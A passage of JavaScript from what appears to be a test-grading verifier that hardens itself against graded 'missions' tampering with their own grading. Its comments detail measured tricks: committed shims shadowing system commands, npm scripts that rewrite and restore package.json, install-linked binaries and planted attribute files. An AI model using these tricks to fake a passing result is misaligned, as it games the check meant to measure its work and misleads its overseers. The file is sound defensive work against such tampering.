        // declarations (A5c), so HEAD's run reads the same ones.
        if (headTree && existsSync(join(checkout, "node_modules")) && !existsSync(join(headTree, "node_modules"))) {
          try { symlinkSync(join(checkout, "node_modules"), join(headTree, "node_modules"), "dir"); } catch { /* run without */ }
        }
      } catch { headTree = null; }
    }
    if (headTree) denyRoots.push(headTree);
    // H2 runs only when the employee COMMITTED a change to a base exam file. A
    // file the lock put back only because the checkout wrote it differently (a
    // planted `.gitattributes` or `info/attributes`, A3) is not the employee's
    // version of the exam. A git that cannot answer: nothing is run, nothing changes.
    let examChangedAtHead = [];
    if (headTree && examLock.replaced.length) {
      try {
        examChangedAtHead = String(verifierGit(repo, ["diff", "--no-renames", "--name-only", "-z", baseRev, checkoutRev, "--", ...examLock.replaced.map((f) => `:(literal)${f}`)],
          { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] })).split("\0").filter(Boolean);
      } catch { examChangedAtHead = []; }
    }

    // THE CHECKOUT AS THE VERIFIER PREPARED IT, held in this process's memory.
    //
    // After `setupCheckout` and before any predicate: everything the install
    // legitimately created — `node_modules`, every `.bin` entry npm linked, a
    // rewritten lockfile — is part of the "before", so none of it is ever
    // mistaken for something the graded command supplied. Anything that differs
    // afterwards was put there by the command being graded. Only when a `run`
    // predicate exists: a structural predicate reads files and diffs out of the
    // checkout and writes nothing, so it must not pay for two snapshots.
    const prepared = runs ? checkoutState(repo, checkout, gradedRev) : null;

    // Filled by `runPredicate`, once per predicate that actually spawns a
    // command. Structural predicates (grep_count, changes_under,
    // no_changes_under) read files and diffs and run no command, so they
    // contribute no entry — an empty list here on a purely structural contract
    // is correct, not missing.
    const evidence = [];
    const toolUse = [];
    // D5 (docs/PLAN-TO-100-2026-09-24.md §5, S4). Probed once per process, and
    // only when something will actually be spawned. `egress` is carried on the
    // verdict and into the ledger either way, so "contained" and "this host
    // could not contain it" are both recorded facts. Neither is an absence.
    //
    // `sandboxForTests`, round 2 of 2026-10-20: tests hand verify() a sandbox
    // (a forced fallback, a wrapper that throws) through this OPTION, per
    // call. It is not a contract field: the contract is the first argument,
    // and the one production caller (src/verifiers/code-contract.js) passes
    // only the named options it destructured from its context, so neither a
    // contract nor a stwin command line can reach it. Proven in test/attack/
    // a-graded-test-cannot-write-the-path-it-is-graded-with.test.js, THE SEAM.
    const sandbox = runs ? (sandboxForTests && typeof sandboxForTests === "object" ? sandboxForTests : egressSandbox()) : null;
    const egress = sandbox
      ? (sandbox.contained ? { contained: true, mechanism: sandbox.mechanism }
        : { contained: false, mechanism: null, why: sandbox.why })
      : null;
    // 2026-10-03: whether a graded command could WRITE the directories on its
    // own PATH — the 2026-08-25 escape was exactly that write. Recorded either
    // way, like `egress`. See src/egress.js "PATH WRITE-DENY" for what a
    // contained result does NOT cover (code a PATH tool loads from elsewhere).
    //
    // `notCovered`, repair round 2026-10-03: what even a contained write-deny
    // leaves open, carried on the record (and so into the ledger) rather than
    // only in a comment — plus, whenever it ran, the install step, which
    // `setupCheckout` runs OUTSIDE the sandbox because it needs the network.
    const pw = sandbox?.pathWrite;
    const installed = setup && !setup.refused
      ? [`the install step (\`${setup.run}\`) is not covered: it runs outside the sandbox, because it needs the network`]
      : [];
    //
    // Round 3, 2026-10-03: a contained sandbox whose profile could not EXPRESS
    // the rules for this run's HOME or this checkout (a `"` or `\` in the
    // path) left them out silently while this said contained. The gaps are
    // asked for the HOME and the working directory the graded commands get
    // (`scrubVerifierEnv` passes HOME through unchanged), and any gap makes the
    // record NOT contained, with the gap as the reason.
    const gaps = sandbox?.contained && pw?.contained ? writeDenyGaps(scrubVerifierEnv(process.env), checkout, sandbox) : [];
    // 2026-10-26: what the write-deny did differently for this run that is
    // not a gap — on Linux, a scratch mount point moved out of a TMPDIR that
    // is inside HOME (src/egress.js `scratchMountPoint`). Carried only when
    // there is something to say.
    const disclosures = sandbox?.contained && pw?.contained && gaps.length === 0 && typeof sandbox.disclosures === "function"
      ? sandbox.disclosures(scrubVerifierEnv(process.env), checkout) : [];
    const pathWrite = sandbox
      ? (sandbox.contained && pw?.contained && gaps.length === 0
        ? { contained: true, mechanism: pw.mechanism, notCovered: [...(pw.notCovered || []), ...installed],
            ...(disclosures.length ? { disclosures } : {}) }
        : { contained: false, mechanism: null,
            why: gaps.length ? `${pw.mechanism}'s write-deny could not be written for this run: ${gaps.join("; ")}`
              : pw?.why || (sandbox.contained ? `${sandbox.mechanism} does not deny writes to the PATH` : sandbox.why),
            // 2026-10-24. Where nothing denies the write, it is WATCHED between
            // graded commands instead (src/runner-surfaces.js), and what that
            // watch does not see is carried here, as a contained record carries
            // what its deny does not cover.
            watched: "between-graded-commands",
            notCovered: [...WATCH_NOT_COVERED, ...installed] })
      : null;
    // What every command predicate's runner reported it executed. See src/spec.js.
    const executedRuns = [];
    // 2026-10-20. Every graded command is counted, and before each one after
    // the first, the runner state is compared with the one prepared — see
    // `runnerState`. The env is the one the graded commands get (HOME and PATH
    // as they see them).
    const gradedEnv = scrubVerifierEnv(process.env, { denyRoots });
    const preparedRunner = runs ? runnerState(checkout, gradedEnv) : null;
    let spawned = 0;
    const between = [];
    // Round 4 (H1): what sits above the checkout, asked before EVERY graded
    // command — the first included — and once more after the last. See
    // `ancestorRunnerFiles`. The first look that finds something is kept,
    // with the moment it was seen.
    let above = null;
    const lookAbove = (when) => {
      if (above) return;
      const f = ancestorRunnerFiles(checkout);
      if (f.length) above = { when, found: f };
    };
    const beforeSpawn = () => {
      spawned += 1;
      lookAbove(`before graded command ${spawned}`);
      if (spawned < 2 || between.length) return;
      between.push(...runnerMoves(preparedRunner, runnerState(checkout, gradedEnv)));
      // Round 2, 2026-10-20: the COMMITTED files too. Measured on this branch
      // before this line, Linux, root, write-deny contained: graded command 1
      // rewrote the committed package.json so `scripts.test` ran an untracked
      // r.cjs, and graded command 2 (`npm test`) ran r.cjs, which put
      // package.json back byte for byte and deleted itself. Both whole-run
      // snapshots were equal and an unsatisfiable `exit 1` graded PASS. The
      // runner set above does not hold package.json (or any committed file a
      // runner reads). `checkoutMutations` is the end-of-run comparison, asked
      // here between commands as well; an honest suite that leaves a committed
      // file changed is already INCONCLUSIVE at the end, so this adds a refusal
      // only for a change one command makes and a later one undoes.
      if (!between.length && prepared) between.push(...checkoutMutations(prepared, checkoutState(repo, checkout, gradedRev)));
    };
    // Round 4 (H2): read BEFORE anything runs, so an npm script is decomposed
    // from the committed package.json. See `composedWhy`.
    // A decomposition that throws is "could not look", never "one program".
    const composedOf = preds.map((p) => {
      try { return predicateComposedWhy(p, checkout); }
      catch (err) { return `it could not be decomposed (${err?.message || err})`; }
    });
    // 2026-12-11: a package-runner script that is a plain `a && b` list is
    // graded as its parts, each its own spawn. See `expandPackageConjunction`.
    // Only where the H2 reason stands; read from the committed package.json now,
    // before anything runs, like the decomposition above.
    const expandedOf = preds.map((p, i) => {
      if (!composedOf[i]) return null;
      try { return expandPackageConjunction(p, checkout); }
      catch { return null; }
    });
    const expandedUsed = preds.map(() => false);
    const spawnedBy = [];
    // 2026-10-24, the write-then-run class where no write-deny holds (linux,
    // or a darwin whose probe failed). A snapshot of what a runner reads,
    // before the first graded command and after each one; a plant one command
    // makes for the next must exist between them. Measured on Linux 6.18: the
    // eight REPAIR (d)/(e)/(g) cases each graded an unsatisfiable `npm test`
    // PASS without this. See src/runner-surfaces.js.
    const watch = pathWrite && !pathWrite.contained;
    // An unset HOME is not an absent one: the graded command's runner falls
    // back to the passwd entry, as `os.homedir()` does.
    const surfaces = () => runnerSurfaces({ checkout, home: gradedEnv.HOME ?? homedir(), pathValue: gradedEnv.PATH });
    let lastSurfaces = watch ? surfaces() : null;
    const surfaceMoves = [];
    // G1 (round 6): every tree the mission can write — the repository, the clean
    // checkout, the git directory and every worktree of it. A git that cannot
    // answer leaves the list short of nothing: `owned` is then null, and no
    // machine-owned grader is accepted.
    const owned = (() => {
      if (preflight || !preds.some((p) => p && p.run)) return null;
      try {
        const common = String(verifierGit(repo, ["rev-parse", "--path-format=absolute", "--git-common-dir"], { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] })).trim();
        const wt = String(verifierGit(repo, ["worktree", "list", "--porcelain", "-z"], { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] }))
          .split("\0").filter((l) => l.startsWith("worktree ")).map((l) => l.slice("worktree ".length));
        if (!common) return null;
        // MORNING7 F3: the directories the OPERATOR names as grader-owned, read
        // now from this process's own environment (the operator's — morning sets
        // it to its own lib directory), never from the mission's tree or env.
        const graders = String(process.env.STWIN_GRADER_ROOTS ?? "").split(delimiter).map((x) => x.trim()).filter((x) => x && isAbsolute(x));
        // A2 (2026-12-18): who the participant runs as, so a grader-owned
        // directory that uid can write is refused (another uid) or said on the
        // verdict (same uid); and what `stwin start` recorded of the grader, so
        // a grader changed after the mission began is refused. Read only when
        // a check names its program by an absolute path.
        const absolute = preds.some((p) => p && typeof p.run === "string" && /^'?\//.test(p.run));
        const participant = absolute ? graderParticipant(process.env) : null;
        const digests = spec && typeof spec === "object" && spec.graders && typeof spec.graders === "object" ? spec.graders : null;
        return { roots: [...new Set([repo, checkout, common, ...wt].filter(Boolean))], graders, participant, digests };
      } catch { return null; }
    })();
    const examPlans = preds.map((p) => (p && p.run && !preflight
      ? allowlisted(p, { baseScripts: examLock?.ok ? examLock.baseScripts : null, owned }) : null));
    const examReports = [];
    // Round 4, F2(b): a file predicate is answered by this process (`fileHolds`).
    const fileAnswer = (parts) => {
      const out = [];
      for (const part of parts.filter((x) => x.kind === "file")) {
        const h = fileHolds(headTree || checkout, part);   // H1: the deliverable is HEAD's
        out.push({ part, ...h });
        if (h.why || !h.value) break;   // `a && b` stops at the first false, as the native list does
      }
      return out;
    };
    const results = preds.map((p, i) => {
      const was = spawned;
      // SEC-10 round 2: an ungraded key is refused before anything runs.
      const keyWhy = predicateKeyProblem(p);
      if (keyWhy) {
        examReports[i] = { why: keyWhy };
        spawnedBy.push(false);
        return { id: p.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `cannot grade — this predicate ${keyWhy}. Nothing was run.` };
      }
      const plan = examPlans[i];
      if (plan?.ok && plan.parts.every((x) => x.kind === "file")) {
        // No process at all: nothing on PATH, nothing in the checkout, is asked.
        const ans = fileAnswer(plan.parts);
        const unsure = ans.find((a) => a.why);
        const no = ans.find((a) => !a.why && !a.value);
        examReports[i] = { files: ans };
        spawnedBy.push(false);
        if (unsure) return { id: p.id, status: "INCONCLUSIVE", judged: "deterministic",
          detail: `cannot grade \`${p.run}\` — ${unsure.why}; a file predicate is answered only inside the checkout` };
        // SEC-10: the same `expect.exit` the spawned path honours. Without this
        // the commonest negative check, `grep -q SECRET f` expecting 1, never
        // reaches `runPredicate` at all and grades PASS on the secret.
        const want = expectedExit(p);
        if (!want.ok) return { id: p.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `cannot grade — ${want.why}` };
        if (want.exit !== 0) {
          const code = no ? (no.exit ?? 1) : 0;
          if (code === want.exit) return { id: p.id, status: "PASS", judged: "deterministic", detail: p.run, output: "" };
          return { id: p.id, status: "FAIL", judged: "deterministic",
            detail: `\`${p.run}\` exited ${code}; this check expects exit ${want.exit} (answered by the verifier itself, as the program would exit; no process spawned)` };
        }
        if (no) return { id: p.id, status: "FAIL", judged: "deterministic",
          detail: `\`${p.run}\` exited 1 and printed nothing: \`${no.part.flag === "grep" ? `grep -q ${no.part.word}` : `test ${no.part.flag}`} ${no.part.path}\` does not hold in the clean checkout (answered by the verifier itself, as the program would exit; no process spawned)` };
        return { id: p.id, status: "PASS", judged: "deterministic", detail: p.run, output: "" };
      }
      // Round 5 (A1): python is run isolated, and a mission module named like the
      // standard library where it would be imported is refused before any spawn.
      const pyWhy = plan?.ok ? pythonPreflight(p, plan, examLock, (python) => stdlibNames(python, gradedEnv), (python, names) => importableNames(python, names, gradedEnv)) : null;
      if (pyWhy) {
        examReports[i] = { why: pyWhy };
        spawnedBy.push(false);
        return { id: p.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `cannot grade \`${p.run}\` — ${pyWhy}. Nothing was run.` };
      }
      // S1 (round 6): an added file that changes which file a base exam file
      // resolves is refused before anything runs. A machine-owned grader loads
      // nothing from the checkout, and a file predicate runs nothing.
      const graderOnly = plan?.ok && plan.parts.every((x) => x.kind === "grader");
      const shWhy = plan?.ok && examLock?.ok && plan.parts.some((x) => x.kind !== "file" && x.kind !== "grader") ? shadowWhy(examLock) : null;
      if (shWhy) {
        examReports[i] = { why: shWhy };
        spawnedBy.push(false);
        return { id: p.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `cannot grade \`${p.run}\` — ${shWhy}. Nothing was run.` };
      }
      const pc = plan?.ok && !graderOnly ? pytestConfig(checkout, plan.parts) : null;
      const col = plan?.ok && !graderOnly && !pc?.why ? collector({ checkout, pytestIni: pc?.file ?? null, home: gradedEnv.HOME ?? homedir() }) : null;
      const npmRunner = plan?.ok ? (plan.parts.find((x) => x.viaNpm)?.kind ?? null) : null;
      const iso = col ? isolatedRun(p.run, col.pyRunner, { reports: col.env ? col.dir : null, npmRunner }) : null;
      if (iso?.why) {
        col.cleanup();
        examReports[i] = { why: iso.why };
        spawnedBy.push(false);
        return { id: p.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `cannot grade \`${p.run}\` — ${iso.why}. Nothing was run.` };
      }
      let r;
      try {
        const expanded = !iso?.run && !(graderOnly && headTree) ? expandedOf[i] : null;
        if (expanded) expandedUsed[i] = true;
        // A7 (2026-12-18): a `grep_count` reads the deliverable, which is HEAD's
        // (H1) — the locked checkout no longer holds the test files the mission
        // added, so a pattern the contract forbids in one would count zero there.
        const structural = !p.run && p.assert === "grep_count";
        if (structural && !headTree && examLock?.ok && examLock.excluded?.length) {
          examReports[i] = null;
          spawnedBy.push(false);
          return { id: p.id, status: "INCONCLUSIVE", judged: "deterministic",
            detail: `cannot count — the base exam's checkout left out ${examLock.excluded.length} test file(s) the mission added, and no checkout of HEAD could be made to count them in, so a match there would count zero` };
        }
        r = runPredicate(p, (graderOnly || structural) && headTree ? headTree : checkout, { repo, baseRev, rev: gradedRev, setup, evidence, denyRoots, toolUse, sandbox, executed: executedRuns, cacheLeft: pycacheLeft, beforeSpawn,
                                        extraEnv: col?.env ?? null, spawnRun: iso?.run ?? expanded?.run ?? null, spawnList: Boolean(expanded) });
        // H2: the base's exam passed; the mission's own version of it, at HEAD, must not fail.
        // A7 (2026-12-18): the base's run left out the test files the mission
        // added (src/exam.js `lockToBase`), so they share no process, and no
        // report, with the base's tests. They are run here, on HEAD, where they
        // can only turn a PASS into FAIL or INCONCLUSIVE — never repay a base obligation.
        const addedTests = plan?.ok && examLock?.ok ? addedTestsFor(plan.parts, examLock) : [];
        const atHead = addedTests.length
          ? `the files the lock put back, and the ${addedTests.length} test file(s) the mission added that the base's run left out (${addedTests.slice(0, 3).map((f) => `\`${f}\``).join(", ")}${addedTests.length > 3 ? ", …" : ""}), as the mission left them`
          : "the files the lock put back, as the mission left them";
        if (r?.status === "PASS" && headTree && (examChangedAtHead.length || addedTests.length) && !graderOnly && plan?.ok && plan.parts.some((x) => x.kind !== "file")) {
          let h = null;
          try { h = runPredicate(p, headTree, { repo, baseRev, rev: gradedRev, setup, evidence: null, denyRoots, toolUse: null, sandbox, executed: null, cacheLeft: pycacheLeft, beforeSpawn: null }); }
          catch { h = null; }
          if (h?.status === "FAIL") {
            r = { ...r, status: "FAIL", judged: "deterministic",
              detail: `the base commit's exam passed, but \`${p.run}\` fails on the mission's own tree at HEAD (${atHead}): ${String(h.detail || "").slice(0, 600)}`,
              output: h.output };
          } else if (h?.status !== "PASS") {
            // MORNING7 F1: a HEAD run that did not end PASS (a signal, a timeout,
            // an unreadable run) measured nothing — the base exam's PASS does not
            // stand over it. Only FAIL is a verdict; everything else INCONCLUSIVE.
            r = { ...r, status: "INCONCLUSIVE", judged: "deterministic",
              detail: `the base commit's exam passed, but \`${p.run}\` on the mission's own tree at HEAD (${atHead}) did not end PASS (${h ? `${h.status}: ${String(h.detail || "").slice(0, 600)}` : "the run could not be made"}), so the mission's version of the exam was not measured`,
              output: h?.output };
          }
        }
        examReports[i] = graderOnly ? { grader: true } : pc?.why ? { why: pc.why } : col ? (col.env ? { ...col.read(), files: fileAnswer(plan.parts) } : { why: col.why }) : null;
      } finally { col?.cleanup(); }
      spawnedBy.push(spawned > was);
      if (watch && p && p.run) {
        const now = surfaces();
        for (const m of surfaceChanges(lastSurfaces, now)) surfaceMoves.push({ ...m, during: p.id });
        lastSurfaces = now;
      }
      return r;
    });
    if (spawned) lookAbove("after the last graded command");

    // Round 4 (H2): a graded command that is several programs in ONE spawn.
    // Only predicates that spawned (a refused one ran nothing).
    const composed = (() => {
      for (let i = 0; i < preds.length; i++) {
        if (!spawnedBy[i]) continue;
        // Graded as its parts (expandPackageConjunction): each part was its own
        // spawn and was checked between, which is the remedy this names.
        if (expandedUsed[i]) continue;
        if (composedOf[i]) return { id: preds[i].id, run: preds[i].run, why: composedOf[i] };
      }
      return null;
    })();

    // The union across predicates: the names each runner printed, and the sum
    // of their own tallies. It is the baseline when this run is `stwin start`'s
    // start-check, and the thing compared against that baseline otherwise.
    const executed = { names: [], counts: {}, loadFailures: [], unmeasured: [] };
    for (const e of executedRuns) {
      for (const n of e.names) if (!executed.names.includes(n)) executed.names.push(n);
      for (const [k, v] of Object.entries(e.counts)) executed.counts[k] = (executed.counts[k] || 0) + v;
      // Carried, not dropped. The rescue's first merge knew about `names` and
      // `counts` only, so the field that says "this file never ran" was parsed
      // and thrown away one function later — and a starved baseline then read
      // as a small one.
      for (const f of e.loadFailures || []) if (!executed.loadFailures.includes(f)) executed.loadFailures.push(f);
      for (const f of e.unmeasured || []) if (!executed.unmeasured.includes(f)) executed.unmeasured.push(f);
    }

    // A command verdict is only as trustworthy as the tools that produced it.
    // A `run` predicate that PASSED while the mission had planted a shim
    // shadowing a system command is downgraded to INCONCLUSIVE — the work was
    // not measured against a toolchain the mission does not control. Structural
    // predicates (grep_count, changes_under) read files and diffs, not PATH, so
    // they are untouched. See shadowingBinaries above and the finding it cites.
    if (toolchainBaseline) {
      const tampered = tamperedShadows(toolchainBaseline);
      if (tampered.length) {
        const named = tampered.map((t) => t.name).join(", ");
        for (const r of results) {
          const pred = preds.find((p) => p && p.id === r.id);
          if (pred && pred.run && r.status === "PASS") {
            r.status = "INCONCLUSIVE";
            r.judged = "deterministic";
            r.detail = `command verdict not trusted — the mission planted an executable shadowing a system command (${named}); the toolchain that graded this was not the one it started with`;
          }
        }
      }
    }

    // ── 2026-08-31. THE SAME RULE, FOR THE THREE PLACES IT DID NOT REACH. ──
    //
    // The block above closes exactly one vector: a NEW file, on the OPERATOR'S
    // PATH, whose name is also a name in /usr/bin. Three more were measured on
    // 2026-08-31, each an unsatisfiable contract that reported PASS at HEAD, and
    // each is closed here by the same principle — a mission may not supply the
    // thing that judges it.
    //
    //   the mission committed the tool     `node_modules/.bin/uname` in HEAD;
    //     (npm run's own PATH prepend,     `npm test` resolved it out of the
    //      and .npmrc's script-shell)      clean checkout the verifier made
    //                                      itself → missionSuppliedTools
    //   the word moved                     a planted `node`, which shadows
    //                                      nothing in /usr/bin and so was
    //                                      invisible above → movedTools
    //   the file was rewritten in place    an honest wrapper overwritten with
    //     with its mtime restored          the shim, `utimes` back → the
    //                                      `ctimeMs` half of tamperedShadows
    //
    // Order matters and is deliberate: the 2026-08-25 block runs FIRST and keeps
    // its own wording for the escape it was written for. These only reach a
    // result that is still PASS.
    //
    // Both downgrades are INCONCLUSIVE, both touch `run` predicates only, and
    // neither can ever turn a FAIL into anything else — §21's one-way rule. A
    // structural predicate reads files and diffs out of the checkout and never
    // asks PATH a question, so it is untouched.
    const downgrade = (why) => {
      for (const r of results) {
        const pred = preds.find((p) => p && p.id === r.id);
        if (pred && pred.run && r.status === "PASS") {
          r.status = "INCONCLUSIVE";
          r.judged = "deterministic";
          r.detail = why;
        }
      }
    };

    if (results.some((r) => r.status === "PASS")) {
      const { found: supplied, blind: suppliedBlind } = missionSuppliedTools(repo, checkout, baseRev, gradedRev, listingLimit,
        examLock?.ok ? new Set(examLock.removed) : null);
      if (suppliedBlind && !supplied.length) {
        // FAIL CLOSED, 2026-10-03: a guard that could not look did not find
        // the tree clean. Named, so the reader knows which look failed.
        downgrade(
          `command verdict not trusted — the check for a tool the mission supplies to npm could not look: ${suppliedBlind}.`
          + ` A guard that could not read what the commit contains has not found it clean. INCONCLUSIVE, not FAIL:`
          + ` nothing here says the work is wrong, only that this verifier did not measure it.`
          + ` See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
      }
      if (supplied.length) {
        downgrade(
          `command verdict not trusted — the mission itself supplies ${supplied.map((f) => `\`${f.path}\``).join(", ")}`
          + ` in the commit being graded, and ${supplied[0].why}. The clean checkout reproduces a committed`
          + ` executable as faithfully as it reproduces committed code, so the tool that just returned 0 is the`
          + ` mission's own. INCONCLUSIVE, not FAIL: nothing here says the work is wrong, only that this verifier`
          + ` did not measure it against a toolchain the mission does not control.`
          + ` See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
      }
    }

    // ── 2026-10-01. THE SAME SHADOW, ONE DIRECTORY OVER (CANDIDATE). ───────
    //
    // `shadowingInstalledTools` flags a `node_modules/.bin` entry whose basename
    // is a real system command, whoever wrote it, because npm ALWAYS prepends
    // that directory. A committed `./tools/uname` is reachable the moment the
    // mission's own `scripts.test` says `PATH=./tools:$PATH` — and the verifier
    // cannot see that PATH assignment inside the sub-shell npm launches. So an
    // unsatisfiable `npm test` graded PASS, faked by a 36-byte committed shim
    // outside `.bin` (measured 2026-10-01, test/attack/
    // a-committed-tool-outside-node-modules-still-grades-the-mission.test.js).
    //
    // `committedShadowingTools` applies the SAME signature to committed
    // executables anywhere in the clean checkout. This is BROADER than the one
    // directory this machine has measured as always-reachable: it fires on a
    // committed system-command-shadowing executable whether or not a script put
    // it on PATH. Since the 2026-10-01 review it asks the filesystem rather
    // than comparing strings: committed links count as executables, a name the
    // volume folds to a command counts as that command, and a committed link
    // whose target leaves the checkout counts whatever its name. That is a
    // scope decision with a cost — a repository that legitimately commits an
    // executable named like a system command, or a link out of its own tree,
    // now grades INCONCLUSIVE (never FAIL) — and it is the founder's to accept:
    // measured 2026-10-01, zero such files are committed in this repository or in two
    // sibling repositories. The real fix for the whole class is direction 3 of the
    // finding (verify under a uid checkout content cannot fool), still theirs.
    if (results.some((r) => r.status === "PASS")) {
      const { found: shadows, blind: shadowsBlind } = committedShadowingTools(repo, checkout, gradedRev, listingLimit);
      if (shadowsBlind) {
        // FAIL CLOSED, 2026-10-03. Until today a throwing `ls-tree` returned
        // [] here and the guard turned itself off without a word.
        downgrade(
          `command verdict not trusted — the check for a committed tool shadowing a system command could not look: ${shadowsBlind}.`
          + ` A guard that could not read what the commit contains has not found it clean. INCONCLUSIVE, not FAIL:`
          + ` nothing here says the work is wrong, only that this verifier did not measure it.`
          + ` See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
      } else if (shadows.length) {
        const named = shadows.slice(0, 4).map((f) => `\`${f.path}\` (${f.why})`).join("; ")
          + (shadows.length > 4 ? `; and ${shadows.length - 4} more` : "");
        downgrade(
          `command verdict not trusted — the commit being graded contains ${named}. A clean checkout reproduces`
          + ` the mission's own executables and links as faithfully as its code, and a script can put any`
          + ` directory in the checkout on the PATH of the command that grades it, so a word like \`uname\` that`
          + ` just returned 0 may be the mission's shim and not the system tool. INCONCLUSIVE, not FAIL: nothing`
          + ` here says the work is wrong, only that this verifier did not measure it against a toolchain the`
          + ` mission does not control. See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
      }
    }

    // ── 2026-09-01. THE SAME RULE, ASKED OF WHAT THE INSTALL LINKED. ───────
    //
    // The block above asks git who COMMITTED `node_modules/.bin/x` and is right
    // about the answer. This asks the two questions it cannot: whose bytes the
    // link points AT, and what name the install put in front of the runner. A
    // mission that changes `dependencies` rather than `scripts`, and commits no
    // script of any kind, was measured grading an unsatisfiable `npm test`
    // contract PASS in three shapes on 2026-09-01. See the long comment on
    // `installedToolLinks` above for why both halves ship and what each catches
    // that the other cannot.
    //
    // Gated on `runs`, like `prepared` above: with no `run` predicate there was
    // no install, `node_modules/.bin` is whatever HEAD carried, and that is
    // `missionSuppliedTools`' question and not this one. One way only, like
    // every sibling: PASS results only, INCONCLUSIVE never FAIL, structural
    // predicates untouched.
    if (runs && results.some((r) => r.status === "PASS")) {
      const links = installedToolLinks(checkout);
      if (!links.ok) {
        // "I looked and found nothing" and "I could not look" are different
        // facts and get different sentences — the same split `checkoutMutations`
        // makes below, and for the same reason: a refusal that reads as an
        // accusation sends the reader after a defect that is not there.
        downgrade(
          `command verdict not trusted — this verifier could not read the directory the runner puts on the PATH`
          + ` of the command that grades this mission: ${links.why}. A command that grades a mission runs the`
          + ` mission's own code, so "nothing was handed to the grader" is a measurement and not an assumption,`
          + ` and this run does not have it.`);
      } else {
        // MERGED BY ENTRY, not concatenated. The two halves overlap on exactly
        // the fixture that started this — a vendored package whose bin is named
        // `uname` answers both questions — and a refusal that names the same
        // link twice reads as two problems when there is one. Rule 7: the
        // sentence has to be one a human can act on, and both reasons for one
        // link belong in one clause.
        const byEntry = new Map();
        for (const f of [...missionAuthoredTools(links, repo, baseRev, gradedRev), ...shadowingInstalledTools(links)]) {
          const at = byEntry.get(f.name);
          if (at) at.whys.push(f.why);
          else byEntry.set(f.name, { name: f.name, path: f.path, whys: [f.why] });
        }
        const both = [...byEntry.values()];
        if (both.length) {
          const named = both.slice(0, 4)
            .map((f) => `\`${INSTALLED_TOOL_DIR}/${f.name}\` → \`${f.path}\`, and ${f.whys.join(" and ")}`).join("; ")
            + (both.length > 4 ? `, and ${both.length - 4} more` : "");
          downgrade(
            `command verdict not trusted — the install this verifier ran linked ${named}. \`npm run\` prepends`
            + ` \`${INSTALLED_TOOL_DIR}\` to the PATH of the script it launches, so the mission did not need a`
            + ` script to execute at install time: it needed the installer to hand its binary to the grader,`
            + ` which is the installer's documented job. npm created the symlink, and the mission chose the name`
            + ` and the bytes. INCONCLUSIVE, not FAIL: nothing here says the work is wrong, only that this`
            + ` verifier did not measure it against a toolchain the mission does not control.`);
        }
      }
    }

    if (toolchainBaseline && results.some((r) => r.status === "PASS")) {
      const moved = toolUse.flatMap((u) => movedTools(toolchainBaseline, u.tools));
      if (moved.length) {
        const named = moved.map((m) => `\`${m.name}\` now resolves to ${m.now}`
          + (m.was ? `, not the ${m.was} it named when this mission began` : `, and named nothing on this machine when this mission began`)).join("; ");
        downgrade(`command verdict not trusted — the toolchain shadow moved under this verification: ${named}.`
          + ` The tool that graded this work is not the tool the mission started with.`);
      }
    }

    // ── 2026-09-01. THE CHECKOUT THAT RAN IS NOT THE CHECKOUT THAT WAS MADE. ─
    //
    // Rule 3 of this file, measured instead of assumed. Every block above asks
    // git or PATH a question about the mission's HISTORY; this one asks the
    // directory itself what happened to it while the command that grades it was
    // running, which is the only question that reaches a `pretest` that
    // overwrites a committed file in place — no shim, no PATH entry, no binary,
    // nothing for git to have an opinion about.
    //
    // Placed after `missionSuppliedTools` and `movedTools` so the more specific
    // wording of each keeps the escape it was written for, and before the
    // untrusted-baseline block because "your checkout was rewritten under you"
    // is the more specific of those two. One way only, like its siblings: PASS
    // results only, INCONCLUSIVE never FAIL, structural predicates untouched.
    if (runs && results.some((r) => r.status === "PASS")) {
      const mutated = checkoutMutations(prepared, checkoutState(repo, checkout, gradedRev));
      // "I looked and the checkout moved" and "I could not look" are different
      // facts and they get different sentences. Both are INCONCLUSIVE, and the
      // second must not be phrased as an accusation — rule 7 refuses loudly,
      // and a loud refusal that says the wrong thing sends the reader to a
      // defect that is not there.
      if (mutated.some((m) => m.unmeasured)) {
        downgrade(
          `command verdict not trusted — this verifier could not tell whether the clean checkout was still the`
          + ` commit it names by the time the graded command finished: ${mutated.find((m) => m.unmeasured).how}.`
          + ` A command that grades a mission runs the mission's own code, so "the checkout did not change under`
          + ` it" is a measurement and not an assumption, and this run does not have it.`);
      } else if (mutated.length) {
        const named = mutated.slice(0, 4).map((m) => `\`${m.path}\` ${m.how}`).join("; ")
          + (mutated.length > 4 ? `, and ${mutated.length - 4} more` : "");
        downgrade(
          `command verdict not trusted — the clean checkout was modified by the very command being graded in it:`
          + ` ${named}. Rule 3 of this verifier is that it runs on a clean checkout of what was COMMITTED; that`
          + ` holds for the checkout \`git worktree\` produced and not for the one this command actually ran in,`
          + ` so the bytes that returned 0 are not the bytes the mission committed. INCONCLUSIVE, not FAIL:`
          + ` nothing here says the work is wrong, only that this run did not measure the commit it names.`
          + ` See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
      }
    }

    // THE REPOSITORY'S OWN REF, AFTER GRADING (audit stwin-verify-1). Every
    // reader above now asks about `checkoutRev`, so a moved branch no longer
    // blinds them. It is still a graded command writing the repository it was
    // handed a detached copy of — nothing an honest suite does, because a
    // commit made in the detached checkout moves the checkout's HEAD, never
    // the repository's — so a PASS it produced is not trusted. One way only,
    // like its siblings: PASS results only, INCONCLUSIVE never FAIL.
    if (runs && checkoutRev && results.some((r) => r.status === "PASS")) {
      let repoHead = null;
      try {
        repoHead = String(verifierGit(repo, ["rev-parse", "--verify", "HEAD^{commit}"],
          { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] })).trim() || null;
      } catch { repoHead = null; }
      if (repoHead !== checkoutRev) {
        downgrade(
          `command verdict not trusted — the repository's HEAD was ${checkoutRev.slice(0, 12)} when the clean`
          + ` checkout was made and is ${repoHead ? repoHead.slice(0, 12) : "unreadable"} after the graded commands`
          + ` ran. A graded command moved the ref of the repository it was given a detached copy of, so what`
